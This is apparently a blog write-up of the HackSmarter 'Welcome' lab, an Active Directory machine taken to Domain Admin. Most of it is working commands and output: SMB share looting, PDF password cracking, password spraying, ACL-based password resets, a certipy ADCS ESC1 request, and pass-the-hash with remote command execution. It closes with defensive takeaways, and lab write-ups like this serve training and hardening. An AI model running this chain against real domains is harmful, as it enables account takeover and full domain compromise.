---
layout: post
title: "nighthawk - HackSmarter - Welcome"
date: 2026-12-07
description: "Assume-breach AD machine: HR share → password-protected PDF → default onboarding password → ACL chain (GenericAll, ForceChangePassword) → ADCS ESC1 → Domain Admin."
---

## Description

Assume-breach Active Directory box. We start with one low-privileged credential and a single
domain controller: `DC01` (`10.1.60.224`, Windows Server 2022 Build 20348, domain
`welcome.local`). No CVE is used anywhere in this chain — the entire path to Domain Admin is
permissions abuse and one misconfigured certificate template.

Starting credential, handed over as the result of a successful phishing engagement:

```text
e.hills:Il0vemyj0b2025!
```

The chain, end to end:

```text
e.hills ──READ──▶ "Human Resources" share ──▶ protected PDF ──▶ Welcome2025!@
      └─▶ a.harris ─MemberOf─▶ HR ─GenericAll─▶ i.park
              └─MemberOf─▶ HelpDesk ─ForceChangePassword─▶ svc_ca
                      └─▶ ADCS ESC1 (Welcome-Template) ──▶ Administrator
```

![](/assets/img/hacksmarter/welcome/01.webp)

## Enumeration

### SMB — where the low-priv user can read

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ nxc smb 10.1.60.224 -u e.hills -p 'Il0vemyj0b2025!'
SMB  10.1.60.224  445  DC01  [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB  10.1.60.224  445  DC01  [+] WELCOME.local\e.hills:Il0vemyj0b2025!
```

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ nxc smb 10.1.60.224 -u e.hills -p 'Il0vemyj0b2025!' --shares
SMB  10.1.60.224  445  DC01  [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB  10.1.60.224  445  DC01  [+] WELCOME.local\e.hills:Il0vemyj0b2025!
SMB  10.1.60.224  445  DC01  [*] Enumerated shares
SMB  10.1.60.224  445  DC01  Share           Permissions     Remark
SMB  10.1.60.224  445  DC01  -----           -----------     ------
SMB  10.1.60.224  445  DC01  ADMIN$                          Remote Admin
SMB  10.1.60.224  445  DC01  C$                              Default share
SMB  10.1.60.224  445  DC01  Human Resources READ
SMB  10.1.60.224  445  DC01  IPC$            READ            Remote IPC
SMB  10.1.60.224  445  DC01  NETLOGON        READ            Logon server share
SMB  10.1.60.224  445  DC01  SYSVOL          READ            Logon server share
```

![](/assets/img/hacksmarter/welcome/02.webp)

`e.hills` is nothing special — but it can read `Human Resources`. That share is the whole
initial access.

### Pulling the share

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ impacket-smbclient e.hills@10.1.60.224
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

Password:
Type help for list of commands
# shares
ADMIN$
C$
Human Resources
IPC$
NETLOGON
SYSVOL
# use "Human Resources"
[-] SMB SessionError: code: 0xc00000cc - STATUS_BAD_NETWORK_NAME - {Network Name Not Found} The specified share name cannot be found on the remote server.
# use use 'Human Resources'
[-] SMB SessionError: code: 0xc00000cc - STATUS_BAD_NETWORK_NAME - {Network Name Not Found} The specified share name cannot be found on the remote server.
# use Human Resources
# ls
drw-rw-rw-          0  Sun Sep 14 00:21:16 2025 .
drw-rw-rw-          0  Sat Sep 13 21:11:19 2025 ..
-rw-rw-rw-      84715  Sun Sep 14 00:21:16 2025 Welcome 2025 Holiday Schedule.pdf
-rw-rw-rw-      81466  Sun Sep 14 00:21:16 2025 Welcome Benefits.pdf
-rw-rw-rw-      82644  Sun Sep 14 00:21:16 2025 Welcome Handbook Excerpts.pdf
-rw-rw-rw-      79823  Sun Sep 14 00:21:16 2025 Welcome Performance Review Guide.pdf
-rw-rw-rw-      89511  Sun Sep 14 00:21:16 2025 Welcome Start Guide.pdf
# mget *
[*] Downloading Welcome 2025 Holiday Schedule.pdf
[*] Downloading Welcome Benefits.pdf
[*] Downloading Welcome Handbook Excerpts.pdf
[*] Downloading Welcome Performance Review Guide.pdf
[*] Downloading Welcome Start Guide.pdf
#
```

**Gotcha worth remembering:** `impacket-smbclient` resolves the share name literally — wrapping
`Human Resources` in quotes sends the quotes as part of the name and you get
`STATUS_BAD_NETWORK_NAME`. Type it bare: `use Human Resources`.

![](/assets/img/hacksmarter/welcome/03.webp)

### The PDFs are "protected"

Opening them prompts for a password:

![](/assets/img/hacksmarter/welcome/04.webp)

`pdf2john` + `hashcat` is a two-liner against a PDF that was only ever meant to keep honest
employees out:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ pdf2john Start.pdf > hash.txt

┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ cat hash.txt
Start.pdf:$pdf$4*4*128*-1060*1*16*fc591b1749ad08498b60ce3a81947b8c*32*9abeeb4695a10ac7b5e6558d39ee8c8300000000000000000000000000000000*32*e3e7eecc056a1ca2a2b0298352b0970f96ff1503022a1146e322e2f215dfd6be
```

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome/pdf2hashcat]
└─$ hashcat -m 10500 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
...
$pdf$4*4*128*-1060*1*16*fc591b1749ad08498b60ce3a81947b8c*32*9abeeb4695a10ac7b5e6558d39ee8c8300000000000000000000000000000000*32*e3e7eecc056a1ca2a2b0298352b0970f96ff1503022a1146e322e2f215dfd6be:humanresources
...
Status...........: Cracked
```

Six and a half percent into `rockyou.txt`, at 1.3 MH/s on the CPU — call it one second. The
password was the filename's own subject: `humanresources`.

![](/assets/img/hacksmarter/welcome/05.webp)

Inside the onboarding guide: the **default password every new starter is given**.

![](/assets/img/hacksmarter/welcome/06.webp)

```text
Welcome2025!@
```

The document even tells you what to do with it: it lands in the `Users` OU and *must* be
changed on first logon. Which means some accounts never did.

## Foothold — spraying the default password

Enumerate the directory with the one credential we have:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ nxc smb 10.1.60.224 -u e.hills -p 'Il0vemyj0b2025!' --rid-brute | awk -F'\\' '{print $2}' | awk '{print $1}' | sort -u
Administrator
a.harris
Allowed
Cert
Cloneable
DC01$
Denied
DnsAdmins
DnsUpdateProxy
Domain
e.blanch
e.hills
e.hills:Il0vemyj0b2025!
Enterprise
Group
Guest
HelpDesk
HR
i.park
IT
j.crickets
j.johnson
Key
krbtgt
Protected
RAS
Read-only
Schema
svc_ca
svc_web
```

![](/assets/img/hacksmarter/welcome/07.webp)

Note what the parser did: `--rid-brute` returns **groups and computers as well as users**, so
the list is polluted with `Domain`, `Enterprise`, `krbtgt`, `Denied`… Spraying that as-is just
burns lockout budget on objects that can't authenticate. Filter to real user objects first.

We sprayed anyway, with `--continue-on-success` so one hit doesn't stop the run:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ nxc smb 10.1.60.224 -u users.txt -p 'Welcome2025!@' --continue-on-success
SMB  10.1.60.224  445  DC01  [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB  10.1.60.224  445  DC01  [-] WELCOME.local\Administrator:Welcome2025!@ STATUS_LOGON_FAILURE
SMB  10.1.60.224  445  DC01  [+] WELCOME.local\a.harris:Welcome2025!@
SMB  10.1.60.224  445  DC01  [-] WELCOME.local\Allowed:Welcome2025!@ STATUS_LOGON_FAILURE
...
SMB  10.1.60.224  445  DC01  [-] WELCOME.local\svc_web:Welcome2025!@ STATUS_LOGON_FAILURE
```

![](/assets/img/hacksmarter/welcome/08.webp)

One hit: `a.harris:Welcome2025!@` — the default password, never rotated. That is the foothold.

## Privilege escalation — pure ACL abuse

Collect the domain with the credential we started with (BloodHound CE's Python collector):

```shell
┌──(venv)─(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ bloodhound-ce-python -u e.hills -p 'Il0vemyj0b2025!' -d welcome.local -ns 10.1.60.224 -c All --zip
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: welcome.local
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (dc01.welcome.local:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: dc01.welcome.local
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.welcome.local
INFO: Found 12 users
INFO: Found 55 groups
INFO: Found 2 gpos
INFO: Found 3 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.WELCOME.local
INFO: Done in 00M 51S
INFO: Compressing output into 20261207130153_bloodhound.zip
```

(The TGT warning is just missing DNS for `dc01.welcome.local` — no `/etc/hosts` entry. Collection
completes over LDAP either way.)

### Hop 1 — HR has GenericAll over i.park

![](/assets/img/hacksmarter/welcome/09.webp)

`a.harris` → `MemberOf` → `HR` → **`GenericAll`** → `i.park`. `GenericAll` on a user includes
the right to reset their password. No old password needed, so no cracking:

```shell
┌──(venv)─(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ net rpc password 'i.park' 'newP@ssword2026' -U 'welcome.local'/'a.harris'%'Welcome2025!@' -S '10.1.60.224'
```

![](/assets/img/hacksmarter/welcome/10.webp)

### Hop 2 — HelpDesk has ForceChangePassword over the service accounts

`i.park` → `MemberOf` → `HelpDesk` → **`ForceChangePassword`** → `svc_web` **and** `svc_ca`:

![](/assets/img/hacksmarter/welcome/11.webp)

Same command, new principal, twice:

```shell
┌──(venv)─(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ net rpc password 'svc_ca' 'newP@ssword2026' -U 'welcome.local'/'i.park'%'newP@ssword2026' -S '10.1.60.224'

┌──(venv)─(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ net rpc password 'svc_web' 'newP@ssword2026' -U 'welcome.local'/'i.park'%'newP@ssword2026' -S '10.1.60.224'
```

Two password resets and we hold a service account. `svc_ca` is a naming hint worth following:
anything called `*_ca` or `*_adcs` exists because of the certificate authority.

## Domain compromise — ADCS ESC1

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ certipy find -u svc_ca -p 'newP@ssword2026' -dc-ip 10.1.60.224 -stdout -vulnerable
```

![](/assets/img/hacksmarter/welcome/12.webp)

```text
[+] User Enrollable Principals   : WELCOME.LOCAL\svc_ca
[!] Vulnerabilities
    ESC1  : Enrollee supplies subject and template allows client authentication.
    ESC17 : Enrollee supplies subject and template allows server authentication.
```

The template `Welcome-Template` on CA `WELCOME-CA` lets the *enrollee supply the subject* while
still permitting client authentication, and `svc_ca` is allowed to enrol. That is ESC1: ask for
a certificate with somebody else's name in it.

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ certipy req -u svc_ca -p 'newP@ssword2026' -ca WELCOME-CA -template Welcome-Template -upn Administrator@welcome.local -dc-ip 10.1.60.224
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 22
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@welcome.local'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

Then authenticate with it — PKINIT gives a TGT for whoever the certificate claims to be, and
UnPAC-the-hash pulls the NTLM hash out of that TGT:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ certipy auth -pfx administrator.pfx -dc-ip 10.1.60.224
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator@welcome.local'
[*] Using principal: 'administrator@welcome.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@welcome.local': aad3b435b51404eeaad3b435b51404ee:0cf1b799460a39c852068b7c0574677a
```

Note the warning: the certificate carries **no object SID**, which under strong certificate
mapping (KB5014754) is exactly the case hardened DCs reject. It worked here because the DC is
in the permissive mode — in a hardened environment you'd add `-sid` to bind the SID into the
certificate.

Pass-the-hash to confirm:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ nxc smb 10.1.60.224 -u Administrator -H 0cf1b799460a39c852068b7c0574677a
SMB  10.1.60.224  445  DC01  [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB  10.1.60.224  445  DC01  [+] WELCOME.local\Administrator:0cf1b799460a39c852068b7c0574677a (Pwn3d!)
```

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Welcome]
└─$ nxc smb 10.1.60.224 -u Administrator -H 0cf1b799460a39c852068b7c0574677a -x 'dir c:\Users\'
```

![](/assets/img/hacksmarter/welcome/13.webp)

Domain Admin on the DC. `root.txt` off the Administrator desktop, in a WinRM session:

![](/assets/img/hacksmarter/welcome/14.webp)

## Takeaways

- **A password-protected document is not a secret.** The HR share was readable by every
  authenticated user, and the "protected" PDF inside it contained the default onboarding
  password in plaintext. Cracking the PDF cost one second against `rockyou.txt`; even
  without cracking, the PDF's own password was the name of its subject.
- **Default passwords survive contact with users.** `Welcome2025!@` was documented as
  "must be changed on first logon" and one real account still had it. One spray request per
  account found it — no lockout, no noise.
- **Filter your user list.** `--rid-brute` returns groups and machine accounts too; spraying
  `Domain`, `Enterprise` and `krbtgt` is wasted attempts and lockout risk on a live client.
  Extract `objectClass=user` first, then spray.
- **Two ACL edges replaced the entire exploit chain.** `GenericAll` (password reset, no old
  password needed) then `ForceChangePassword` — both legitimate delegated rights, both
  unmonitored, both trivially abused with `net rpc password`. ACL hygiene is the fix:
  who really needs reset rights over a *service* account?
- **Naming is intelligence.** `svc_ca` pointed straight at the CA. `certipy find -vulnerable`
  turned a service account into Domain Admin because one template allowed
  enrollee-supplied subject with client auth. Templates are the highest-leverage misconfiguration
  in AD: audit `ENROLLEE_SUPPLIES_SUBJECT` before anyone asks.
- **Watch the SID warning.** `Certificate has no object SID` is the difference between this
  working and being rejected. Enforcing strong certificate mapping (KB5014754, full mode) kills
  the naive ESC1 request — and is the reason "ESC1 still works" is not a safe assumption in
  2026.
